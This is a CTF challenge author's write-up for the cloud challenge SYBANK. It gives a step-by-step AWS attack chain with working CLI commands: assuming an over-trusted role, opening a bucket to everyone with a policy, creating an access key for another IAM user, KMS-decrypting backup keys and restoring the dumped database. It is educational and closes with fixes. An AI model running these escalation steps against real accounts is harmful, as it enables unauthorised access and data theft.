---
title: "PwnSec 2k26 - [Cloud] SYBANK"
date: 2026-09-13
description: "Write-up for SYBANK, the cloud challenge I wrote for PwnSec 2k26. A key in a test file leads through an open role, a bucket policy, a Vim swap file and a KMS key to the bank's database."
tags: [ctf, challenge-author, aws, iam, kms, cloud-security]
---

SYBANK is the cloud challenge I wrote for PwnSec 2k26. I didn't want a flag sitting in a public bucket, and I didn't want a puzzle built on obscure IAM behaviour either. Every step is a misconfiguration that shows up in real AWS accounts, and you need all of them to get to the database.

The challenge runs against a hosted AWS-compatible endpoint, so set this first:

```bash
# export AWS_ENDPOINT_URL="https://localhost:8888"   # only if you're running LocalStack yourself
export AWS_ENDPOINT_URL="https://28abecb4e9659ba9.chal.ctf.ae"
```

Without it, the `aws` CLI talks to real AWS and every call is denied.

## Step 1: a key in a test file

You start with a company name and an employee, and no credentials, so the first step is OSINT.

The employee's LinkedIn bio has a username, `blvkrose`. Sherlock finds a GitHub account under it:

```bash
sherlock blvkrose
```

The repo is public. The application code is clean, but one of the tests isn't:

```python
# in one of the tests/test_*.py files
AWS_ACCESS_KEY_ID     = "AKIA................"
AWS_SECRET_ACCESS_KEY = "................................"
```

This is a common way keys leak. Someone needs an integration test to reach S3, pastes a real key in for now, and it stays in the git history. Secret scanners catch it, but only if you run them on the tests too.

## Step 2: a role anyone can assume

Configure the key and check who you are:

```bash
aws configure                 # the leaked AKIA key + secret
aws sts get-caller-identity
```

`get-caller-identity` can't be denied, so it always tells you the account ID and the principal behind a key. This one is a low-privilege dev user. On its own it can't do much, so look at which roles exist:

```bash
aws iam list-roles
```

There's a role called `assumeRole-dba`. A role's trust policy decides who can assume it, and this one lets anyone in the account do it:

```bash
aws sts assume-role \
  --role-arn arn:aws:iam::000000000000:role/assumeRole-dba \
  --role-session-name dba
```

You get temporary credentials back (access key, secret key and session token). Save them as a profile so you can keep track of which identity you're using:

```bash
aws configure --profile dba          # the assume-role output, session token included
aws sts get-caller-identity --profile dba
aws --profile dba s3 ls
```

Two buckets are interesting:

```bash
aws --profile dba s3 ls s3://sybank-dev-s3rdsbackupfiles   # encrypted RDS backups
aws --profile dba s3 ls s3://sybank-dev-s3filesharing      # has a .automation.sh.swp
```

## Step 3: granting yourself access with a bucket policy

`.automation.sh.swp` is a Vim swap file. When you open a file, Vim writes the buffer to a hidden `.<name>.swp` next to it. If the editor crashes or the file gets copied around, the swap file stays behind with whatever was being edited, including values the final script was meant to keep out.

The dba role can list the file but `GetObject` is denied. It does have `s3:PutBucketPolicy`, though, so it can rewrite the bucket policy and grant the read itself:

```bash
aws --profile dba s3api put-bucket-policy \
  --bucket sybank-dev-s3filesharing \
  --policy '{
    "Version": "2012-10-17",
    "Statement": [{
      "Effect": "Allow",
      "Principal": "*",
      "Action": "s3:GetObject",
      "Resource": "arn:aws:s3:::sybank-dev-s3filesharing/*"
    }]
  }'
```

This is the step I most wanted people to take away. Access to an S3 object is allowed if either the identity policy or the bucket policy allows it. So anyone with `s3:PutBucketPolicy` can give themselves full access to the bucket, and it should be treated as an admin permission.

Download the file:

```bash
aws --profile dba s3 cp s3://sybank-dev-s3filesharing/.automation.sh.swp .
```

`vim -r .automation.sh.swp` recovers it, and `strings` works too. The script mentions a second IAM user, `dba-sec`, and the dba role is allowed to manage it. You don't need its password or an existing key. You can create a new key:

```bash
aws iam create-access-key --user-name dba-sec --profile dba
```

`iam:CreateAccessKey` on another user means you can always get working credentials for that user, which is why attackers use it for persistence.

## Step 4: the same user reads the backups and decrypts the key

Set up the new key:

```bash
aws configure --profile sec
aws sts get-caller-identity --profile sec
```

This user has fewer permissions than dba. Listing all buckets fails, but the backups bucket works:

```bash
aws --profile sec s3 ls                                       # AccessDenied
aws --profile sec s3 ls s3://sybank-dev-s3rdsbackupfiles      # works
```

The backups are in timestamped folders. List one and download its contents:

```bash
for i in $(aws --profile sec s3 ls s3://sybank-dev-s3rdsbackupfiles/dumps/20260912_194858/ | awk '{print $4}'); do
  aws --profile sec s3 cp s3://sybank-dev-s3rdsbackupfiles/dumps/20260912_194858/$i . ;
done
```

If nothing downloads, check that both commands use the same timestamp. A wrong folder in the copy fails silently.

Each folder has three files:

- `sy_internal_<ts>.keyblob.b64`: the data key, encrypted with KMS and base64-encoded
- `sy_internal_<ts>.globals.sql.enc`: Postgres roles and users, encrypted with OpenSSL
- `sy_internal_<ts>.dump.enc`: the `pg_dump` itself, encrypted with OpenSSL

This is envelope encryption. The data is encrypted with a random key, that key is encrypted with a KMS key, and the encrypted key is stored next to the data. To read the data you need KMS to decrypt the key first.

The problem is that this user can read the backups and also call `kms:Decrypt`, so the encryption doesn't protect anything from it:

```bash
aws --profile sec kms decrypt \
  --ciphertext-blob file://sy_internal_20260911_161409.keyblob.b64
```

The `Plaintext` field is `+vQ1WujEvTODEdX3QfVawyt4H1rJaRE59SdOkdLDI4U=`, which is the passphrase for both dumps. They were encrypted with AES-256-CBC and PBKDF2:

```bash
openssl enc -d -aes-256-cbc -pbkdf2 \
  -pass pass:+vQ1WujEvTODEdX3QfVawyt4H1rJaRE59SdOkdLDI4U= \
  -in sy_internal_20260911_161409.globals.sql.enc -out globals

openssl enc -d -aes-256-cbc -pbkdf2 \
  -pass pass:+vQ1WujEvTODEdX3QfVawyt4H1rJaRE59SdOkdLDI4U= \
  -in sy_internal_20260911_161409.dump.enc -out dump
```

The cryptography here is fine. The mistake is giving one identity both permissions. If reading the backups and decrypting the key were split across two identities, this step wouldn't work.

The same user can also read Secrets Manager, where the database connection details are:

```bash
aws --profile sec secretsmanager list-secrets --region us-east-1
aws --profile sec secretsmanager get-secret-value --secret-id dbsec/database --region us-east-1
```

## Step 5: restore the database

The dump is a custom-format `pg_dump`, so restore it into a local Postgres container:

```bash
docker run -d \
  --name postgres \
  -e POSTGRES_PASSWORD=root \
  -p 5432:5432 \
  -v ./db:/tmp \
  postgres:latest
```

Put `globals` and `dump` in `./db` and they show up as `/tmp/globals` and `/tmp/dump` in the container.

Load the globals first. They create the roles that own the tables, and without them `pg_restore` prints a lot of "role does not exist" errors:

```bash
docker exec -it postgres bash

psql -U postgres -f /tmp/globals          # roles and users first
createdb -U postgres sy_internal
pg_restore -U postgres -d sy_internal --clean --if-exists /tmp/dump
psql -U postgres -d sy_internal
```

Then find the table with the flag:

```sql
\dt
SELECT * FROM <the table that obviously holds it>;
```

The flag is in one of the restored tables: `CTF{...}`.

## What went wrong

None of these is unusual, and each one could pass a code review on its own:

1. A live access key committed in a test file.
2. A role whose trust policy lets anyone in the account assume it.
3. `s3:PutBucketPolicy` granted as if it were a minor permission.
4. A Vim swap file left in a shared bucket, and `iam:CreateAccessKey` on another user.
5. One identity allowed to both read the backups and decrypt their key.
6. Backups that restore into a full copy of the database.

Fixing any of them breaks the chain. Scan for secrets before they're pushed, name the principals in trust policies, treat `PutBucketPolicy` and `CreateAccessKey` as admin permissions, keep editor files out of shared storage, and don't let the identity that reads a backup also decrypt its key.

Thanks to everyone who played.
